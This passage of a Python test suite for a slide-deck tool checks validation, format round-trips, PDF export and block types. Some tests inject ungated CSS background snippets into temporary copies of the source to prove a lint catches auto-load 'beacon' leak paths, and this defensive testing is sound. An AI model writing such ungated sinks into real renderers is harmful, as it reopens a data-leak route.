        ({"bg": None, "bgGradient": G}, "gradient in bgGradient only"),
        ({"bgGradient": G}, "solid bg + gradient in bgGradient"),
    ]:
        deck = deck_with(extra)
        if extra.get("bg", 1) is None:
            del deck["lanes"][0]["items"][0]["slides"][0]["bg"]
        rc, out = run_validate(deck)
        if rc == 0 and "gradient" not in out.lower():
            ok(f"validate.py accepts {label}")
        else:
            fail(f"validate.py accepts {label}", f"rc={rc} out={out[:300]}")

    # 4. Block-level solid-color bg fields (no gradient sibling exists there)
    for blocks, where, label in [
        ([{"type": "callout", "text": "x", "bg": G}], "L1/I1/S1/B1: 'bg'", "callout bg"),
        ([{"type": "table", "headers": ["a"], "rows": [["b"]], "headerBg": G}], "'headerBg'", "table headerBg"),
        ([{"type": "icon-row", "items": [{"icon": "Zap", "title": "t", "iconBg": G}]}], "'items[0].iconBg'", "icon-row item iconBg"),
        ([{"type": "grid", "items": [{"bg": G, "blocks": [{"type": "text", "text": "x"}]}]}], "'items[0].bg'", "grid cell bg"),
        ([{"type": "grid", "items": [{"blocks": [{"type": "callout", "text": "x", "bg": G}]}]}], "'items[0].blocks[0].bg'", "nested callout bg in a grid cell"),
    ]:
        rc, out = run_validate(deck_with({}, blocks))
        if rc != 0 and where in out and "contains a CSS gradient" in out:
            ok(f"validate.py rejects a gradient in {label}")
        else:
            fail(f"validate.py rejects a gradient in {label}", f"rc={rc} out={out[:400]}")

    # cols layout (L/R) blocks are checked too
    rc, out = run_validate(deck_with({"layout": "cols", "blocks": [],
                                      "L": [{"type": "callout", "text": "x", "bg": G}],
                                      "R": [{"type": "text", "text": "y"}]}))
    if rc != 0 and "L1/I1/S1/L1: 'bg' contains a CSS gradient" in out:
        ok("validate.py rejects a gradient in a cols-layout L block bg")
    else:
        fail("validate.py gradient in L block bg", f"rc={rc} out={out[:400]}")

    # 5. Every shipped example deck still validates (no false positives in the wild)
    tmpdir = tempfile.mkdtemp()
    try:
        bad = []
        ex_dir = os.path.join(REPO_ROOT, "examples")
        for src in sorted(os.path.join(ex_dir, n) for n in os.listdir(ex_dir) if n.endswith(".vela")):
            dst = os.path.join(tmpdir, os.path.basename(src))  # validate.py may expand in place
            shutil.copy(src, dst)
            r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), dst],
                               capture_output=True, text=True)
            if r.returncode != 0:
                bad.append(os.path.basename(src))
        if not bad:
            ok("all examples/*.vela still pass validate.py")
        else:
            fail("examples failing validate.py", ", ".join(bad))
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


def test_story_slide_fields():
    print("\n── Story Slide Field (validate + compact/turbo) ──")

    sys.path.insert(0, SCRIPTS)
    try:
        from vela import expand_deck, compact_deck, turbo_deck, unturbo_deck
    except Exception as e:
        fail("Import vela.py helpers", str(e))
        return

    def deck_with(slide_extra, blocks=None):
        s = {"title": "S", "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
             "duration": 60, "blocks": blocks or [{"type": "heading", "text": "Hi", "size": "2xl"}]}
        s.update(slide_extra)
        return {"deckTitle": "Story Test",
                "lanes": [{"title": "Main", "items": [{"title": "T", "status": "done", "slides": [s]}]}]}

    def run_validate(deck):
        tmpdir = tempfile.mkdtemp()
        try:
            p = os.path.join(tmpdir, "n.vela")
            with open(p, "w", encoding="utf-8") as f:
                json.dump(deck, f)
            return subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), p],
                                  capture_output=True, text=True)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    def slide0(d):
        return d["lanes"][0]["items"][0]["slides"][0]

    # 1. validate: story must be a boolean
    for extra, label in [({"story": True}, "story: true"), ({"story": False}, "story: false"), ({}, "story absent")]:
        r = run_validate(deck_with(extra))
        if r.returncode == 0:
            ok(f"validate.py accepts {label}")
        else:
            fail(f"validate.py accepts {label}", r.stdout + r.stderr)
    for val in ("true", 1, {}, None):
        r = run_validate(deck_with({"story": val}))
        out = r.stdout + r.stderr
        if r.returncode != 0 and "story must be a boolean" in out:
            ok(f"validate.py rejects story: {val!r}")
        else:
            fail(f"validate.py rejects story: {val!r}", f"rc={r.returncode} out={out[:300]}")

    # 2. compact round-trip keeps story (unknown slide keys pass through)
    deck = deck_with({"story": True})
    rt = expand_deck(compact_deck(copy.deepcopy(deck)))
    if slide0(rt).get("story") is True:
        ok("compact → expand round-trip preserves story")
    else:
        fail("compact → expand round-trip story", f"got {slide0(rt).get('story')!r}")

    # 3. turbo round-trips: story alone, story + imageCols, story + studyNotes, plain
    for extra, label in [
        ({"story": True}, "story"),
        ({"story": True, "imageCols": 3}, "story + imageCols"),
        ({"story": True, "studyNotes": {"text": "n"}}, "story + studyNotes"),
        ({"story": True, "imageCols": 2, "studyNotes": {"text": "n"}}, "story + imageCols + studyNotes"),
    ]:
        d = deck_with(extra)
        back = unturbo_deck(copy.deepcopy(turbo_deck(copy.deepcopy(d))))
        b0 = slide0(back)
        if b0.get("story") is True and b0.get("imageCols") == extra.get("imageCols") \
                and b0.get("studyNotes") == extra.get("studyNotes"):
            ok(f"turbo → unturbo round-trip preserves {label}")
        else:
            fail(f"turbo → unturbo round-trip {label}", f"got {b0!r}")
    arr = turbo_deck(deck_with({"story": True}))[1][0][1][0][3][0]
    if len(arr) == 13 and arr[10] is None and arr[11] is None and arr[12] is True:
        ok("turbo story-only slide uses null placeholders at 10 and 11")
    else:
        fail("turbo story positional encoding", f"arr tail={arr[10:]!r}")
    plain = turbo_deck(deck_with({}))[1][0][1][0][3][0]
    if len(plain) == 10:
        ok("turbo keeps length 10 for slides without story")
    else:
        fail("turbo plain slide length", f"len={len(plain)}")
    off = turbo_deck(deck_with({"story": False}))[1][0][1][0][3][0]
    if len(off) == 10:
        ok("turbo omits story: false")
    else:
        fail("turbo story: false length", f"len={len(off)}")

    # 4. overflow hint: a run of adjacent images counts as one block
    def imgs(n):
        return [{"type": "image", "src": "data:image/png;base64,AAAA"} for _ in range(n)]
    r = run_validate(deck_with({}, blocks=imgs(10)))
    if r.returncode == 0 and "may overflow" not in r.stdout + r.stderr:
        ok("validate.py: 10 adjacent images do not trigger the >7 blocks warning")
    else:
        fail("validate.py 10-image run warning", (r.stdout + r.stderr)[:300])
    mixed = []
    for _ in range(8):
        mixed += [{"type": "text", "text": "t"}]
    r = run_validate(deck_with({}, blocks=mixed))
    if "may overflow" in r.stdout + r.stderr:
        ok("validate.py: 8 non-image blocks still warn")
    else:
        fail("validate.py 8-block warning kept", (r.stdout + r.stderr)[:300])


# ━━━ Deck-Ingress Key Allowlist (structural) ━━━━━━━━━━━━━━━━━━━━━━
def test_deck_key_allowlist_structure():
    print("\n── Deck-Ingress Key Allowlist ──")

    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()

    for name in ("SAFE_SLIDE_KEYS", "SAFE_BLOCK_KEYS"):
        if f"const {name} = new Set([" in imports_src:
            ok(f"{name} allowlist defined")
        else:
            fail(f"{name} allowlist missing")

    # The sanitizers must BUILD from the allowlist, not copy the caller's object.
    if "const clean = { ...block };" not in imports_src and "for (const k of SAFE_BLOCK_KEYS)" in imports_src:
        ok("sanitizeBlock builds from SAFE_BLOCK_KEYS (no wholesale spread)")
    else:
        fail("sanitizeBlock still spreads the caller's block object")
    if "const clean = { ...slide };" not in imports_src and "for (const k of SAFE_SLIDE_KEYS)" in imports_src:
        ok("sanitizeSlide builds from SAFE_SLIDE_KEYS (no wholesale spread)")
    else:
        fail("sanitizeSlide still spreads the caller's slide object")

    # `_` is a reserved renderer-private namespace — nothing may allowlist one.
    for name in ("SAFE_SLIDE_KEYS", "SAFE_BLOCK_KEYS"):
        m = re.search(r'const ' + name + r' = new Set\(\[(.*?)\]\);', imports_src, re.S)
        body = re.sub(r'//[^\n]*', '', m.group(1)) if m else ""
        keys = re.findall(r'"([^"]+)"', body)
        if keys and not any(k.startswith("_") for k in keys):
            ok(f"{name} reserves the '_' namespace (no underscore keys, {len(keys)} keys)")
        else:
            fail(f"{name} underscore reservation", f"keys={[k for k in keys if k.startswith('_')]}")

    # Recursion cap present and wired with an explicit depth argument (a bare
    # .map(sanitizeBlock) would pass the array INDEX as the depth).
    if "const MAX_BLOCK_DEPTH" in imports_src and "if (depth > MAX_BLOCK_DEPTH) return null;" in imports_src:
        ok("sanitizeBlock enforces MAX_BLOCK_DEPTH")
    else:
        fail("sanitizeBlock recursion cap missing")
    code_only = re.sub(r'//[^\n]*', '', imports_src)  # the pattern is named in comments too
    if ".map(sanitizeBlock)" not in code_only:
        ok("no bare .map(sanitizeBlock) (array index cannot leak into depth)")
    else:
        fail("bare .map(sanitizeBlock) leaks the array index into the depth param")

    # Reconciliation: the two other slide-key lists derive from the allowlists.
    engine_src = open(os.path.join(PARTS_DIR, "part-engine.jsx"), encoding="utf-8").read()
    # part-slides.jsx was split (the SLIDE_KEYS paste-detection heuristic now
    # lives in part-slidepanel.jsx); concatenate in build order to search across both.
    slides_src = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-slides.jsx", "part-slidepanel.jsx")
    )
    if re.search(r'SLIDE_ONLY_KEYS[\s\S]{0,400}SAFE_SLIDE_KEYS[\s\S]{0,160}SAFE_BLOCK_KEYS', engine_src):
        ok("part-engine SLIDE_ONLY_KEYS derived from the ingress allowlists")
    else:
        fail("part-engine SLIDE_ONLY_KEYS still hand-maintained")
    if re.search(r'SLIDE_KEYS\s*=\s*new Set\([\s\S]{0,400}SAFE_SLIDE_KEYS\.has', slides_src):
        ok("part-slides SLIDE_KEYS filtered through SAFE_SLIDE_KEYS")
    else:
        fail("part-slides SLIDE_KEYS not reconciled with the allowlist")

    # The key-drift lint must run as part of the parts lint.
    lint_src = open(os.path.join(DEV_SCRIPTS, "lint.py"), encoding="utf-8").read()
    if "def check_deck_key_drift" in lint_src and "errors += check_deck_key_drift(parts_dir)" in lint_src:
        ok("lint.py key-drift check defined and wired into lint_parts")
    else:
        fail("lint.py key-drift check not wired in")
    if "SAFE_SLIDE_KEYS" in lint_src and "_parse_set_literal" in lint_src:
        ok("lint.py parses the allowlists from part-imports.jsx (single source of truth)")
    else:
        fail("lint.py does not parse the allowlists from source")

    # And it must actually pass on the current tree.
    r = subprocess.run([sys.executable, os.path.join(DEV_SCRIPTS, "lint.py"), "--parts", PARTS_DIR],
                       capture_output=True, text=True)
    if r.returncode == 0:
        ok("lint.py --parts passes (no deck key drift)")
    else:
        fail("lint.py --parts reports drift", r.stdout + r.stderr)

    # The drift check must ALSO catch bracket-notation reads (slide["x"] /
    # block['x']), not only dotted member access — SECURITY.md now states this
    # scope. Prove it by injecting a bracket-read of a non-allowlisted key into a
    # throwaway copy of the parts and asserting the lint fails on it.
    if "BRACKET_RE" in lint_src and "BRACKET_RE.findall" in lint_src:
        ok("lint.py wires a bracket-notation read pattern into the drift check")
    else:
        fail("lint.py does not scan bracket-notation reads")
    import tempfile as _tf, shutil as _sh
    _tmp = _tf.mkdtemp(prefix="vela-drift-")
    try:
        for _f in os.listdir(PARTS_DIR):
            if _f.endswith(".jsx"):
                _sh.copyfile(os.path.join(PARTS_DIR, _f), os.path.join(_tmp, _f))
        _victim = os.path.join(_tmp, "part-blocks.jsx")
        with open(_victim, "a", encoding="utf-8") as _fh:
            _fh.write('\nconst _driftProbe = block["nonAllowlistedBogusKey123"];\n')
        _r = subprocess.run([sys.executable, os.path.join(DEV_SCRIPTS, "lint.py"), "--parts", _tmp],
                            capture_output=True, text=True)
        if _r.returncode != 0 and "nonAllowlistedBogusKey123" in (_r.stdout + _r.stderr):
            ok("lint.py catches a bracket-notation read of a non-allowlisted key")
        else:
            fail("lint.py missed a bracket-notation drift read", _r.stdout + _r.stderr)
    finally:
        _sh.rmtree(_tmp, ignore_errors=True)

    # ── CSS fetch-sink encoder-gate (v13.28) ──────────────────────────
    # A deck color reaching a URL-auto-loading CSS property (background /
    # background-image / mask / …) must pass through the cssColor/cssGradient/
    # cssUrl allowlist encoder (fail-closed). The ingress denylist alone is
    # fail-open. This lint enforces complete mediation so a missed sink can't
    # silently reintroduce a CSS auto-load beacon.
    if "def check_css_fetch_sink_gate" in lint_src and "errors += check_css_fetch_sink_gate(parts_dir)" in lint_src:
        ok("lint.py CSS fetch-sink encoder-gate defined and wired into lint_parts")
    else:
        fail("lint.py CSS fetch-sink encoder-gate not wired in")

    # It must PASS on the current tree (every sink already encoder-gated).
    if r.returncode == 0:
        ok("lint.py --parts passes (all CSS fetch-sinks encoder-gated)")
    else:
        fail("lint.py --parts reports an ungated CSS fetch-sink", r.stdout + r.stderr)

    # And it must CATCH both regression shapes: a raw deck color field written
    # straight into a background, and a bare local that holds an un-encoded deck
    # color reaching a background via a template. Prove both on throwaway copies.
    for _label, _inject in (
        ("raw deck color field in a background",
         '\ncase "beacontest1": return <div style={{ background: block.dotColor }} />;\n'),
        ("ungated local color reaching a background",
         '\ncase "beacontest2": { const _bc = item.color || "#000"; return <div style={{ background: `${_bc}08` }} />; }\n'),
    ):
        _tmp2 = _tf.mkdtemp(prefix="vela-beacon-")
        try:
            for _f in os.listdir(PARTS_DIR):
                if _f.endswith(".jsx"):
                    _sh.copyfile(os.path.join(PARTS_DIR, _f), os.path.join(_tmp2, _f))
            with open(os.path.join(_tmp2, "part-blocks.jsx"), "a", encoding="utf-8") as _fh:
                _fh.write(_inject)
            _r2 = subprocess.run([sys.executable, os.path.join(DEV_SCRIPTS, "lint.py"), "--parts", _tmp2],
                                 capture_output=True, text=True)
            if _r2.returncode != 0 and "fetch-sink not encoder-gated" in (_r2.stdout + _r2.stderr):
                ok(f"lint.py catches an ungated CSS fetch-sink ({_label})")
            else:
                fail(f"lint.py missed an ungated CSS fetch-sink ({_label})", _r2.stdout + _r2.stderr)
        finally:
            _sh.rmtree(_tmp2, ignore_errors=True)


# ━━━ PDF Title-Card Export Tests (v12.57 / v12.58) ━━━━━━━━━━━━━━━
def test_review_fix_title_and_shortcuts():
    print("\n── Review-fix guards (receive-path title, Ctrl+E typing, accent 0) ──")
    app = open(os.path.join(PARTS_DIR, "part-app.jsx"), encoding="utf-8").read()
    eng = open(os.path.join(PARTS_DIR, "part-engine.jsx"), encoding="utf-8").read()
    if re.search(r"deckTitle:\s*deck\.deckTitle\s*\?\s*sanitizeDeckTitle\(deck\.deckTitle\)", app):
        ok("deck receive path sanitizes deckTitle")
    else:
        fail("deck receive path must pass deckTitle through sanitizeDeckTitle")
    if re.search(r"const ctrlE = [^;\n]*&& !typing;", app):
        ok("Ctrl/Cmd+E shortcut honours the typing guard")
    else:
        fail("Ctrl/Cmd+E shortcut must include && !typing")
    if "branding.accentHeight ?? 4" in eng and "branding.accentHeight || 4" not in eng:
        ok("Vera prompt respects accentHeight 0")
    else:
        fail("Vera prompt must use a nullish check for accentHeight")


def test_pdf_title_cards():
    print("\n── PDF Title-Card Export Tests ──")

    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    slides_src  = open(os.path.join(PARTS_DIR, "part-slides.jsx"), encoding="utf-8").read()
    # part-pdf.jsx was split (canvas / extract / vector / markdown+html paths);
    # these checks span the canvas modal and the vector modal, so concatenate
    # the split files back in build order to search across all of them.
    pdf_src     = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-pdf.jsx", "part-pdf-extract.jsx", "part-pdf-vector.jsx", "part-export-md.jsx")
    )
    app_src     = open(os.path.join(PARTS_DIR, "part-app.jsx"), encoding="utf-8").read()

    # 1. Shared helper exists and tags its output as a virtual slide
    bm = re.search(r"function buildTitleCardSlide\([^)]*\)\s*\{(.*?)\n\}", imports_src, re.DOTALL)
    if bm and "_virtual: true" in bm.group(1):
        ok("buildTitleCardSlide() exists and marks slide _virtual")
    else:
        fail("buildTitleCardSlide() missing or does not set _virtual: true")

    # 2. Title card uses a light gradient bg (root cause of the dark-box bug was a dark bg)
    if bm and "linear-gradient" in bm.group(1) and "#f8fafc" in bm.group(1):
        ok("buildTitleCardSlide() uses a light gradient background")
    else:
        fail("buildTitleCardSlide() should use a light gradient background")

    # 3. Single source of truth: presentation mode reuses buildTitleCardSlide()
    if "buildTitleCardSlide(" in slides_src:
        ok("part-slides.jsx presentation titleCard reuses buildTitleCardSlide()")
    else:
        fail("part-slides.jsx should reuse buildTitleCardSlide() (single source of truth)")

    # 4. collectAllSlides inserts a title card before each presentCard module's slides
    cm = re.search(r"function collectAllSlides\([^)]*\)\s*\{(.*?)\n\}", pdf_src, re.DOTALL)
    if cm and "item.presentCard" in cm.group(1) and "buildTitleCardSlide(" in cm.group(1):
        ok("collectAllSlides inserts title cards for presentCard modules")
    else:
        fail("collectAllSlides should insert buildTitleCardSlide() for presentCard modules")

    # 5. Export dialog exposes an opt-out toggle + a live count of enabled cards
    if "includeCards" in pdf_src and "titleCardCount" in pdf_src:
        ok("PdfExportModal has includeCards toggle + titleCardCount")
    else:
        fail("PdfExportModal missing includeCards toggle or titleCardCount")

    # 6. Toggling off filters the virtual cards out of the exported set
    if re.search(r"includeCards\s*\?\s*allSlides\s*:\s*allSlides\.filter\(\s*\(s\)\s*=>\s*!s\._virtual", pdf_src):
        ok("includeCards=false filters _virtual cards from export")
    else:
        fail("includeCards toggle should filter !s._virtual from export")

    # 7. titleCardCount counts only the virtual (enabled) cards
    if re.search(r"titleCardCount\s*=\s*useMemo\(\(\)\s*=>\s*allSlides\.filter\(\s*\(s\)\s*=>\s*s\._virtual", pdf_src):
        ok("titleCardCount counts only _virtual cards")
    else:
        fail("titleCardCount should count allSlides.filter(s => s._virtual)")

    # 8. Slide numbering excludes virtual cards in BOTH render paths (raster + vector)
    if pdf_src.count("s._virtual ? 0 : 1") >= 2:
        ok("Slide numbering excludes virtual cards in both render paths")
    else:
        fail("displayTotal should exclude _virtual cards in both render paths")

    # 9. Branding overlays suppressed on virtual title cards in both render paths
    if pdf_src.count("currentSlide._virtual ? null : branding") >= 2:
        ok("Branding suppressed on virtual cards in both render paths")
    else:
        fail("branding should be null for _virtual cards in both render paths")

    # 10. Vector composite-bg fix: gradient hex stop branch before the dark fallback
    grad_branch = re.search(r"rawBgStr\.match\(/#\(\[0-9a-f\]\{3,8\}\)/i\)", pdf_src)
    if grad_branch:
        ok("Vector exporter derives composite bg from gradient's first hex stop")
    else:
        fail("Vector exporter missing gradient-hex composite-bg branch (dark-box fix)")

    # 11. Root invocation passes lanes + branding so cards build with deck accent
    if "collectAllSlides(state.lanes, state.branding)" in app_src:
        ok("part-app.jsx passes lanes + branding to collectAllSlides")
    else:
        fail("part-app.jsx should call collectAllSlides(state.lanes, state.branding)")


# ━━━ New Block Primitives Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def test_checklist_label_roundtrip():
    print("\n── Checklist item.label round-trip (tideline C2) ──")
    sys.path.insert(0, SCRIPTS)
    try:
        from vela import expand_deck, compact_deck, turbo_deck, unturbo_deck
        import importlib
        vmod = importlib.import_module("validate")
    except Exception as e:
        fail("C2: import helpers", str(e))
        return
    def chk(cond, name, detail):
        ok(name) if cond else fail(name, detail)
    items = [{"text": "A", "status": "done", "label": "Shipped"},
             {"text": "B", "status": "blocked"}]
    deck = {"v": 1, "title": "T", "lanes": [{"id": "l1", "title": "L", "items": [
        {"id": "m1", "title": "M", "slides": [{"id": "s1", "title": "S", "blocks": [
            {"type": "checklist", "items": copy.deepcopy(items)}]}]}]}]}
    def cl(d):
        return d["lanes"][0]["items"][0]["slides"][0]["blocks"][0]["items"]
    got = cl(expand_deck(compact_deck(copy.deepcopy(deck))))
    chk(got == items, "C2: compact round-trip keeps checklist label", str(got))
    turbo = turbo_deck(copy.deepcopy(deck))
    got = cl(unturbo_deck(json.loads(json.dumps(turbo))))
    chk(got == items, "C2: turbo round-trip keeps checklist label", str(got))
    # Old turbo item layout (no label slot) still loads
    txt = json.dumps(turbo)
    old_txt = txt.replace(', "Shipped"]', ']')
    got = cl(unturbo_deck(json.loads(old_txt)))
    chk(got[0] == {"text": "A", "status": "done"}, "C2: old turbo checklist items load", str(got))
    # Plain-string items (valid in the app and validate.py) round-trip in every
    # path, alone and mixed with dict items (hunt1 HC3: turbo crashed on them).
    s_items = ["just text", {"text": "B", "status": "blocked", "label": "Waiting"}, "tail"]
    s_deck = copy.deepcopy(deck)
    cl(s_deck)[:] = copy.deepcopy(s_items)
    for label, fn in (
            ("compact", lambda d: expand_deck(compact_deck(d))),
            ("turbo", lambda d: unturbo_deck(json.loads(json.dumps(turbo_deck(d))))),
            ("compact->turbo", lambda d: unturbo_deck(json.loads(json.dumps(turbo_deck(compact_deck(d))))))):
        try:
            got = cl(fn(copy.deepcopy(s_deck)))
        except Exception as e:
            got = f"{type(e).__name__}: {e}"
        chk(got == s_items, f"HC3: {label} round-trip keeps plain-string checklist items", str(got))
    # validate.py
    with tempfile.TemporaryDirectory() as td:
        def run(label):
            d = copy.deepcopy(deck)
            cl(d)[0]["label"] = label
            pth = os.path.join(td, "d.vela")
            open(pth, "w").write(json.dumps(d))
            return vmod.validate(pth)[0]
        errs = run("Shipped")
        chk(not any("checklist label" in e for e in errs), "C2: validate accepts string label", str(errs))
        errs = run(5)
        chk(any("checklist label must be a string" in e for e in errs), "C2: validate rejects non-string label", str(errs))
        errs = run("x" * 201)
        chk(any("exceeds 200" in e for e in errs), "C2: validate rejects over-long label", str(errs))


def test_block_primitives():
    print("\n── Block Primitives Tests ──")

    NEW_BLOCKS = ["comparison", "funnel", "cycle", "number-row", "matrix", "checklist"]

    # 1. All new types in SAFE_BLOCK_TYPES (part-imports.jsx)
    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if f'"{bt}"' in imports_src and "SAFE_BLOCK_TYPES" in imports_src:
            ok(f'"{bt}" in SAFE_BLOCK_TYPES')
        else:
            fail(f'"{bt}" in SAFE_BLOCK_TYPES')

    # 2. All new types in VALID_BLOCK_TYPES (validate.py)
    validate_src = open(os.path.join(SCRIPTS, "validate.py"), encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if f'"{bt}"' in validate_src:
            ok(f'"{bt}" in VALID_BLOCK_TYPES')
        else:
            fail(f'"{bt}" in VALID_BLOCK_TYPES')

    # 3. All new types have renderers in part-blocks.jsx
    blocks_src = open(os.path.join(PARTS_DIR, "part-blocks.jsx"), encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if f'case "{bt}"' in blocks_src:
            ok(f'Renderer for "{bt}" in part-blocks.jsx')
        else:
            fail(f'Renderer for "{bt}" in part-blocks.jsx')

    # 4. Block schema reference documents all new types
    schema_path = os.path.join(SKILL_DIR, "references", "block-schema.md")
    schema_src = open(schema_path, encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if f"### {bt}" in schema_src:
            ok(f'block-schema.md documents "{bt}"')
        else:
            fail(f'block-schema.md documents "{bt}"')

    # 5. SKILL.md mentions all new types
    skill_src = open(os.path.join(SKILL_DIR, "SKILL.md"), encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if bt in skill_src:
            ok(f'SKILL.md mentions "{bt}"')
        else:
            fail(f'SKILL.md mentions "{bt}"')

    # 6. Turbo format has type IDs for all new types
    vela_src = open(os.path.join(SCRIPTS, "vela.py"), encoding="utf-8").read()
    for bt in NEW_BLOCKS:
        if f'"{bt}":' in vela_src and "_BLOCK_TYPE_IDS" in vela_src:
            ok(f'Turbo type ID for "{bt}"')
        else:
            fail(f'Turbo type ID for "{bt}"')

    # 7. Compact format key mappings for new block properties
    new_keys = ["dividerLabel", "centerLabel", "centerSub", "quadrants", "xLeft", "xRight", "yTop", "yBottom"]
    for key in new_keys:
        if f'"{key}"' in vela_src:
            ok(f'Compact key mapping for "{key}"')
        else:
            fail(f'Compact key mapping for "{key}"')

    # 8. Sanitization handles new types (comparison/matrix have nested items)
    if "comparison" in imports_src and "matrix" in imports_src:
        if '["comparison", SUBITEM_SIDE_RULE], ["matrix", SUBITEM_SIDE_RULE]' in imports_src and 'points: SUBITEM_POINT_RULE' in imports_src:
            ok("Sanitization handles comparison/matrix nested items")
        else:
            fail("Sanitization for comparison/matrix")

    if 'clean.type === "funnel"' in imports_src or '"funnel"' in imports_src.split("SAFE_BLOCK_TYPES")[1].split("sanitizeBlock")[0] if "sanitizeBlock" in imports_src else True:
        # funnel/cycle/number-row/checklist use same sanitization as flow/steps/timeline
        sanitize_line = imports_src[imports_src.index("sanitizeBlock"):] if "sanitizeBlock" in imports_src else ""
        if "funnel" in sanitize_line and "cycle" in sanitize_line and "number-row" in sanitize_line and "checklist" in sanitize_line:
            ok("Sanitization includes funnel/cycle/number-row/checklist")
        else:
            fail("Sanitization for funnel/cycle/number-row/checklist")

    # 9. Validate demo deck with new blocks passes
    starter = os.path.join(EXAMPLES, "vela-demo.vela")
    result = subprocess.run(
        [sys.executable, os.path.join(SCRIPTS, "validate.py"), starter],
        capture_output=True, text=True
    )
    if result.returncode == 0:
        ok("vela-demo.vela validates with new block types")
    else:
        fail("vela-demo.vela validation", result.stdout + result.stderr)

    # 10. Demo deck contains all 6 new block types
    deck = json.load(open(starter, encoding="utf-8"))
    modules = [item for lane in deck["lanes"] for item in lane["items"]]
    visible_release_labels = re.findall(
        r"\bv(?:8|9|10|12)(?:\.\d+)?\b|APRIL 2026",
        json.dumps(deck),
        re.I,
    )
    expected_demo_lanes = [
        "Start Here", "Create & Design", "Edit & Organize",
        "Present & Learn", "AI & Automation", "Export & Ship",
    ]
    if ([lane["title"] for lane in deck["lanes"]] == expected_demo_lanes
            and len(modules) == 6
            and all(item.get("slides") for item in modules)
            and not visible_release_labels):
        ok("vela-demo.vela has a focused current-product outline with no empty modules")
    else:
        fail("vela-demo.vela focused current-product outline")

    all_types = set()
    def _collect_block_types(obj):
        if isinstance(obj, dict):
            if "type" in obj:
                all_types.add(obj["type"])
            for v in obj.values():
                _collect_block_types(v)
        elif isinstance(obj, list):
            for v in obj:
                _collect_block_types(v)
    _collect_block_types(deck)
    for bt in NEW_BLOCKS:
        if bt in all_types:
            ok(f'vela-demo.vela has "{bt}" block')
        else:
            fail(f'vela-demo.vela has "{bt}" block')

    # 11. Compact round-trip: compact and expand a deck with new blocks
    vela_py = os.path.join(SCRIPTS, "vela.py")
    tmpdir = tempfile.mkdtemp(prefix="vela-block-test-")
    try:
        test_deck = {
            "deckTitle": "Block Primitives Test",
            "lanes": [{"title": "Test", "items": [{
                "title": "New Blocks",
                "status": "done",
                "slides": [
                    {"bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6", "duration": 60,
                     "blocks": [
                        {"type": "comparison", "items": [
                            {"title": "A", "color": "#ef4444", "items": ["Point 1"]},
                            {"title": "B", "color": "#22c55e", "items": ["Point 2"]}
                        ], "dividerLabel": "VS"},
                        {"type": "funnel", "items": [
                            {"label": "Top", "value": "100", "color": "#3b82f6"},
                            {"label": "Bottom", "value": "10", "color": "#ef4444", "drop": "-90%", "highlight": True}
                        ]},
                        {"type": "cycle", "centerLabel": "Loop", "items": [
                            {"label": "A", "color": "#3b82f6"},
                            {"label": "B", "color": "#22c55e"},
                            {"label": "C", "color": "#f97316"}
                        ]},
                        {"type": "number-row", "items": [
                            {"value": "99%", "label": "Uptime", "icon": "Activity", "color": "#22c55e"},
                            {"value": "42ms", "label": "Latency", "color": "#3b82f6"}
                        ]},
                        {"type": "matrix", "xLeft": "X", "xRight": "Y", "quadrants": [
                            {"title": "Q1", "color": "#22c55e", "items": ["A"]},
                            {"title": "Q2", "color": "#3b82f6", "items": ["B"]},
                            {"title": "Q3", "color": "#f97316", "items": ["C"]},
                            {"title": "Q4", "color": "#ef4444", "items": ["D"]}
                        ]},
                        {"type": "checklist", "items": [
                            {"text": "Done item", "status": "done"},
                            {"text": "Partial item", "status": "partial"},
                            {"text": "Pending item", "status": "pending"},
                            {"text": "Blocked item", "status": "blocked"}
                        ]}
                    ]},
                ]
            }]}]
        }

        deck_path = os.path.join(tmpdir, "test.vela")
        compact_path = os.path.join(tmpdir, "compact.vela")
        expanded_path = os.path.join(tmpdir, "expanded.vela")
        turbo_path = os.path.join(tmpdir, "turbo.vela")

        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # Compact round-trip
        r = subprocess.run([sys.executable, vela_py, "deck", "compact", deck_path, compact_path],
                           capture_output=True, text=True)
        if r.returncode == 0 and os.path.exists(compact_path):
            ok("deck compact succeeds with new block types")
            compact = json.load(open(compact_path, encoding="utf-8"))
            if "S" in compact or "G" in compact:
                ok("Compact output uses short keys")
            else:
                fail("Compact format structure")

            # Expand back
            r2 = subprocess.run([sys.executable, vela_py, "deck", "expand", compact_path, expanded_path],
                                capture_output=True, text=True)
            if r2.returncode == 0 and os.path.exists(expanded_path):
                expanded = json.load(open(expanded_path, encoding="utf-8"))
                # Check all block types survive round-trip
                rt_types = set()
                for lane in expanded.get("lanes", []):
                    for item in lane.get("items", []):
                        for slide in item.get("slides", []):
                            for block in slide.get("blocks", []):
                                rt_types.add(block.get("type"))
                missing = [bt for bt in NEW_BLOCKS if bt not in rt_types]
                if not missing:
                    ok("Compact round-trip preserves all 6 new block types")
                else:
                    fail("Compact round-trip", f"missing: {missing}")
            else:
                fail("deck expand", r2.stdout + r2.stderr)
        else:
            fail("deck compact", r.stdout + r.stderr)

        # Turbo round-trip
        r = subprocess.run([sys.executable, vela_py, "deck", "turbo", deck_path, turbo_path],
                           capture_output=True, text=True)
        if r.returncode == 0 and os.path.exists(turbo_path):
            ok("deck turbo succeeds with new block types")

            # Expand turbo back
            r2 = subprocess.run([sys.executable, vela_py, "deck", "expand", turbo_path, expanded_path],
                                capture_output=True, text=True)
            if r2.returncode == 0 and os.path.exists(expanded_path):
